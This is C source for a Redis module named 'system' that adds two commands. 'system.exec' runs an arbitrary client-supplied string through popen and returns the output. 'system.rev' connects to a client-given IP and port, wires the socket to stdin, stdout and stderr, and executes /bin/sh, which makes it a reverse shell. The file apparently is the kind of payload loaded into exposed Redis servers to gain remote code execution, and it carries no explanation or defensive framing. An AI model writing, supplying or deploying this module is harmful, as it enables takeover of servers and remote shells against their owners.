#include "redismodule.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <sys/types.h>

int DoCommand(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    if (argc != 2) return RedisModule_WrongArity(ctx);

    size_t cmd_len;
    const char *cmd = RedisModule_StringPtrLen(argv[1], &cmd_len);

    size_t size = 4096;
    char *buf = (char *)calloc(1, 256);
    char *output = (char *)calloc(1, size);

    FILE *fp = popen(cmd, "r");
    if (fp == NULL) {
        free(buf);
        free(output);
        return RedisModule_ReplyWithError(ctx, "ERR popen failed");
    }

    while (fgets(buf, 256, fp) != NULL) {
        if (strlen(buf) + strlen(output) >= size - 1) {
            size <<= 1;
            output = (char *)realloc(output, size);
        }
        strcat(output, buf);
    }
    pclose(fp);

    RedisModuleString *ret = RedisModule_CreateString(ctx, output, strlen(output));
    RedisModule_ReplyWithString(ctx, ret);
    RedisModule_FreeString(ctx, ret);
    free(buf);
    free(output);
    return REDISMODULE_OK;
}

int RevShellCommand(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    if (argc != 3) return RedisModule_WrongArity(ctx);

    size_t cmd_len;
    const char *ip = RedisModule_StringPtrLen(argv[1], &cmd_len);
    const char *port_s = RedisModule_StringPtrLen(argv[2], &cmd_len);
    int port = atoi(port_s);

    struct sockaddr_in sa;
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = inet_addr(ip);
    sa.sin_port = htons(port);

    int s = socket(AF_INET, SOCK_STREAM, 0);
    connect(s, (struct sockaddr *)&sa, sizeof(sa));
    dup2(s, 0);
    dup2(s, 1);
    dup2(s, 2);

    char *args[] = {"/bin/sh", NULL};
    execve("/bin/sh", args, NULL);
    return REDISMODULE_OK;
}

int RedisModule_OnLoad(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    if (RedisModule_Init(ctx, "system", 1, REDISMODULE_APIVER_1) == REDISMODULE_ERR)
        return REDISMODULE_ERR;

    if (RedisModule_CreateCommand(ctx, "system.exec",
            DoCommand, "readonly", 0, 0, 0) == REDISMODULE_ERR)
        return REDISMODULE_ERR;

    if (RedisModule_CreateCommand(ctx, "system.rev",
            RevShellCommand, "readonly", 0, 0, 0) == REDISMODULE_ERR)
        return REDISMODULE_ERR;

    return REDISMODULE_OK;
}
